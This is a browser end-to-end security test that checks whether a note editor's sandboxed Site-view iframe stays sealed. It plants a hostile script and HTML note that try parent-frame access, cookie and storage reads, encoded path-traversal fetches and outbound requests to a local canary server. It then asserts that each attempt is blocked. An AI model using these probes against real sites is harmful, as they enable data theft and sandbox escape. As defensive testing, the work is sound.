// The Site view's sealed frame (DESIGN, "The Site view", "The frame"), in
// each engine: para's page of a note, served at a capability's address
// under its own policy, in a frame `sandbox="allow-scripts"` (no
// `allow-same-origin`) that the editor's page makes. The page's own task
// (the switch, its place) is not built yet: the test makes the frame as
// that task will, from the protocol's `site-page`, in the real editor
// page.
//
// Two servers of the Site view's build (scripts/e2e: PANDA_SITE), each its
// own made-up library: one restricted, one trusted. Each engine writes a
// site of its own in them (`blog-ENGINE/`), with a script of the site's
// (`probe.js`, as a theme's would be) that tries what a hostile site
// would, and a note whose raw HTML tries the rest; a server of the test's
// own on another port (the canary) counts what reaches it. Skipped when
// scripts/e2e found no libpandoc to build with.

import * as fs from "node:fs";
import * as http from "node:http";
import type { AddressInfo } from "node:net";
import * as path from "node:path";

import { expect, type Page } from "@playwright/test";

import { test } from "./helpers";

const SITE = process.env.PANDA_SITE ?? "";

function own(kind: "restricted" | "trusted"): { url: string; library: string } {
  const dir = path.join(SITE, kind);
  return { url: fs.readFileSync(path.join(dir, "url"), "utf8").trim(), library: path.join(dir, "library") };
}

const CONFIG = `[site]
title = "Made up"
theme = "para"

[[collections]]
dir = "posts"

[files]
static = ""
`;

/** The site's own script: what a hostile theme would try, each result
 * posted to the parent (`{probe, v}`). */
function probe(canary: string, other: string): string {
  return `(async () => {
  const say = (probe, v) => parent.postMessage({ probe, v }, "*");
  const get = async (u) => {
    try {
      const r = await fetch(u);
      return r.status + ":" + (await r.text()).slice(0, 40);
    } catch (e) {
      return "blocked";
    }
  };
  try { say("parent-document", String(parent.document.title)); } catch (e) { say("parent-document", "blocked"); }
  try { say("parent-pwned", String((parent.pwned = "probe"))); } catch (e) { say("parent-pwned", "blocked"); }
  try { say("storage", String(localStorage.length)); } catch (e) { say("storage", "blocked"); }
  try { say("cookie", String(document.cookie)); } catch (e) { say("cookie", "blocked"); }
  say("own", await get("../f.txt"));
  say("library", await get("/library/a.md"));
  say("up", await get("../../../../library/a.md"));
  say("encoded", await get("../..%2f..%2f..%2flibrary%2fa.md"));
  say("other-library", await get(${JSON.stringify(other)} + "/library/a.md"));
  say("canary", await get(${JSON.stringify(canary)} + "/fetch"));
  try { navigator.sendBeacon(${JSON.stringify(canary)} + "/beacon", "x"); } catch (e) {}
  try { new WebSocket(${JSON.stringify(canary.replace("http", "ws"))} + "/ws"); } catch (e) {}
  try { window.open(${JSON.stringify(canary)} + "/popup"); } catch (e) {}
  try { top.location.href = ${JSON.stringify(canary)} + "/top"; say("top", "no error"); } catch (e) { say("top", "blocked"); }
  addEventListener("message", async (e) => {
    if (e.data && e.data.probe === "again") say("again", await get("../f.txt"));
  });
  say("done", "");
})();
`;
}

/** The note: raw HTML that tries to run inline code and to reach the
 * canary. */
function note(canary: string): string {
  const run = (tag: string) => `parent.postMessage({inline:'${tag}'},'*');fetch('${canary}/ran-${tag}')`;
  return `---
title: A hostile note
---

# Hostile

<script>${run("script")}</script>

<img src="missing.png" onerror="${run("onerror")}">

<script src="../probe.js"></script>

<img src="${canary}/img.png">

<link rel="stylesheet" href="${canary}/style.css">

<link rel="prefetch" href="${canary}/prefetch">

<style>@import url("${canary}/import.css"); h1 { background: url("${canary}/background.png") }</style>

<script src="${canary}/script.js"></script>

<iframe src="${canary}/iframe"></iframe>

<object data="${canary}/object"></object>

<video src="${canary}/video.mp4" autoplay muted></video>

<form id="form" action="${canary}/form"><input name="q"></form>

<meta http-equiv="refresh" content="8; url=${canary}/refresh">

<a id="away" href="${canary}/link">away</a>

<a id="other" href="../other/">the other note</a>

Text after all that.
`;
}

/** Writes the engine's site in `library`. */
function writeSite(library: string, engine: string, canary: string, other: string): string {
  const site = path.join(library, `blog-${engine}`);
  fs.mkdirSync(path.join(site, "posts"), { recursive: true });
  fs.mkdirSync(path.join(site, "static"), { recursive: true });
  fs.writeFileSync(path.join(site, "parasite.toml"), CONFIG);
  fs.writeFileSync(path.join(site, "posts", "note.md"), "---\ntitle: Placeholder\n---\n\nSaved text.\n");
  fs.writeFileSync(path.join(site, "posts", "other.md"), "---\ntitle: Other\n---\n\nOther.\n");
  fs.writeFileSync(path.join(site, "static", "f.txt"), "OWN-FILE");
  fs.writeFileSync(path.join(site, "static", "probe.js"), probe(canary, other));
  fs.writeFileSync(path.join(library, "a.md"), "LIBRARY-FILE\n");
  return `blog-${engine}/posts/note.md`;
}

/** The canary: a server of the test's own, on another port. */
async function canary() {
  const hits: string[] = [];
  const s = http.createServer((req, res) => {
    hits.push(req.url ?? "");
    res.end();
  });
  await new Promise<void>((done) => s.listen(0, "127.0.0.1", done));
  return { url: `http://127.0.0.1:${(s.address() as AddressInfo).port}`, hits, close: () => s.close() };
}

/** In the editor's page: the protocol's Site view of `path`, its text the
 * one given, and a sealed frame showing its page, as the page's task
 * will make it. Every message the frame posts is kept in
 * `window.siteMessages`; `window.siteOff()` ends the view. */
async function showSite(page: Page, notePath: string, text: string): Promise<{ frame: string; url: string }> {
  return await page.evaluate(
    async ([notePath, text]) => {
      const w = window as unknown as Record<string, unknown>;
      const ws = new WebSocket(location.origin.replace(/^http/, "ws") + "/ws");
      await new Promise((r) => (ws.onopen = r));
      let id = 1;
      const waiting = new Map<number, (m: Record<string, unknown>) => void>();
      const pages: Array<Record<string, unknown>> = [];
      ws.onmessage = (e) => {
        const m = JSON.parse(e.data as string) as Record<string, unknown>;
        if (typeof m["id"] === "number" && waiting.has(m["id"])) {
          waiting.get(m["id"])!(m);
          waiting.delete(m["id"]);
        } else if (m["t"] === "site-page") pages.push(m);
      };
      const request = (r: Record<string, unknown>) =>
        new Promise<Record<string, unknown>>((res) => {
          const n = id++;
          waiting.set(n, res);
          ws.send(JSON.stringify({ ...r, id: n }));
        });
      await request({ t: "hello", protocol: 0, client: "site.spec" });
      const opened = await request({ t: "open", path: notePath });
      const len = (opened["text"] as string).length;
      const pushed = await request({
        t: "push",
        path: notePath,
        version: opened["version"],
        updates: [{ client: "site.spec", changes: [[len, ...text.split("\n")]] }],
      });
      if (pushed["accepted"] !== true) throw new Error(JSON.stringify(pushed));
      const on = await request({ t: "site", path: notePath });
      if (on["t"] !== "ok") throw new Error(JSON.stringify(on));
      let p: Record<string, unknown> | undefined;
      for (let i = 0; i < 2400 && p === undefined; i++) {
        p = pages.find((m) => typeof m["html"] === "string" && (m["html"] as string).includes("Hostile"));
        if (p === undefined) await new Promise((r) => setTimeout(r, 50));
      }
      if (p === undefined) throw new Error("no page: " + JSON.stringify(pages));
      const messages: unknown[] = [];
      w["siteMessages"] = messages;
      const f = document.createElement("iframe");
      f.id = "site-test-frame";
      f.setAttribute("sandbox", "allow-scripts");
      f.style.cssText = "position:fixed;right:0;bottom:0;width:400px;height:300px";
      addEventListener("message", (e) => {
        if (e.source === f.contentWindow) messages.push({ origin: e.origin, data: e.data });
      });
      f.src = (p["frame"] as string) + (p["url"] as string);
      document.body.append(f);
      w["siteOff"] = () => request({ t: "site", path: notePath, on: false });
      w["siteLink"] = (url: string) => request({ t: "site-link", url });
      return { frame: p["frame"] as string, url: p["url"] as string };
    },
    [notePath, text] as const,
  );
}

type Got = { origin: string; data: Record<string, unknown> };
const got = (page: Page) => page.evaluate(() => (window as unknown as { siteMessages: unknown[] }).siteMessages) as Promise<Got[]>;
const probes = (msgs: Got[]) => Object.fromEntries(msgs.filter((m) => typeof m.data?.["probe"] === "string").map((m) => [m.data["probe"], m.data["v"]]));

for (const kind of ["restricted", "trusted"] as const) {
  test(`the Site view's frame is sealed: ${kind}`, async ({ page }, info) => {
    test.setTimeout(150_000);
    test.skip(SITE === "", "no libpandoc: scripts/e2e built no Site view");
    const engine = info.project.name;
    const server = own(kind);
    const other = own(kind === "restricted" ? "trusted" : "restricted");
    const c = await canary();
    try {
      const notePath = writeSite(server.library, engine, c.url, other.url);
      // (Playwright reports a request a policy stopped before it left as
      // a failed one: what left is what got an answer, and what the
      // canary saw)
      const answered: string[] = [];
      page.context().on("response", (r) => answered.push(r.url()));
      await page.goto(server.url);
      await expect(page.locator("#editor")).toBeVisible();
      const start = page.url();
      const shown = await showSite(page, notePath, note(c.url));
      const shownAt = Date.now();
      expect(shown.frame).toMatch(/^\/site\/[0-9a-f]{32}\/$/);

      // Panda's script ran first (ready), and the site's own (probe.js)
      await expect.poll(async () => probes(await got(page))["done"], { timeout: 20_000 }).toBe("");
      const msgs = await got(page);
      expect(msgs.some((m) => m.data?.["panda"] === "ready")).toBe(true);
      // the frame has no origin of the editor's: every message from "null"
      expect(new Set(msgs.map((m) => m.origin))).toEqual(new Set(["null"]));
      const p = probes(msgs);
      expect(p["parent-document"]).toBe("blocked");
      expect(p["parent-pwned"]).toBe("blocked");
      expect(p["storage"]).toBe("blocked");
      expect(p["cookie"]).toBe("blocked");
      // its own files, nothing else of this server's or another's
      expect(p["own"]).toBe("200:OWN-FILE");
      for (const k of ["library", "up", "encoded", "other-library", "canary"]) {
        expect(p[k], k).not.toContain("LIBRARY-FILE");
        expect(p[k], k).toBe("blocked");
      }
      // the page is in the frame
      const frame = page.frameLocator("#site-test-frame");
      await expect(frame.locator("body")).toContainText("Text after all that.");
      // a link followed: the frame stays (Panda's script stops it) and
      // tells the page, which asks the server whose note it is
      await frame.locator("#away").click();
      await frame.locator("#other").click();
      await page.waitForTimeout(300);
      expect(page.url()).toBe(start);
      const links = (await got(page)).filter((m) => m.data?.["panda"] === "link").map((m) => m.data["href"] as string);
      expect(links).toContain(`${c.url}/link`);
      const otherHref = links.find((h) => h.endsWith("/other/"));
      expect(otherHref).toBeDefined();
      const root = new URL(shown.frame, server.url).href;
      const named = await page.evaluate((u) => (window as unknown as { siteLink: (u: string) => Promise<{ note: string }> }).siteLink(u), otherHref!.slice(root.length));
      expect(named.note).toBe(`blog-${engine}/posts/other.md`);
      // inline code of the note's raw HTML: never in a restricted
      // library; a trusted one's page is the site's, its scripts too
      await page.waitForTimeout(1000);
      const inline = (await got(page)).filter((m) => m.data?.["inline"] !== undefined).map((m) => m.data["inline"]);
      if (kind === "restricted") expect(inline).toEqual([]);
      else expect(inline).toContain("script");

      // the capability ends with the view: the frame's own file is gone
      await page.evaluate(() => (window as unknown as { siteOff: () => Promise<unknown> }).siteOff());
      await page.evaluate(() => (document.getElementById("site-test-frame") as HTMLIFrameElement).contentWindow!.postMessage({ probe: "again" }, "*"));
      // (a 404 without CORS's header: the fetch fails, which is the same)
      await expect.poll(async () => probes(await got(page))["again"]).toBeDefined();
      const again = String(probes(await got(page))["again"]);
      expect(again === "blocked" || again.startsWith("404:"), again).toBe(true);

      // past the note's refresh (8 s): the frame went nowhere (Chromium
      // shows its error page in it, the others keep the page), and
      // neither did the editor's page
      await page.waitForTimeout(Math.max(0, 9000 - (Date.now() - shownAt)));
      expect(page.url()).toBe(start);
      await expect(page.locator("#editor")).toBeVisible();
      expect(await page.evaluate(() => (window as unknown as { pwned?: string }).pwned)).toBeUndefined();
      expect(page.context().pages()).toHaveLength(1);
      // nothing reached the canary: no request to another host
      expect(c.hits).toEqual([]);
      expect(answered.filter((u) => u.startsWith(c.url))).toEqual([]);
    } finally {
      c.close();
    }
  });
}
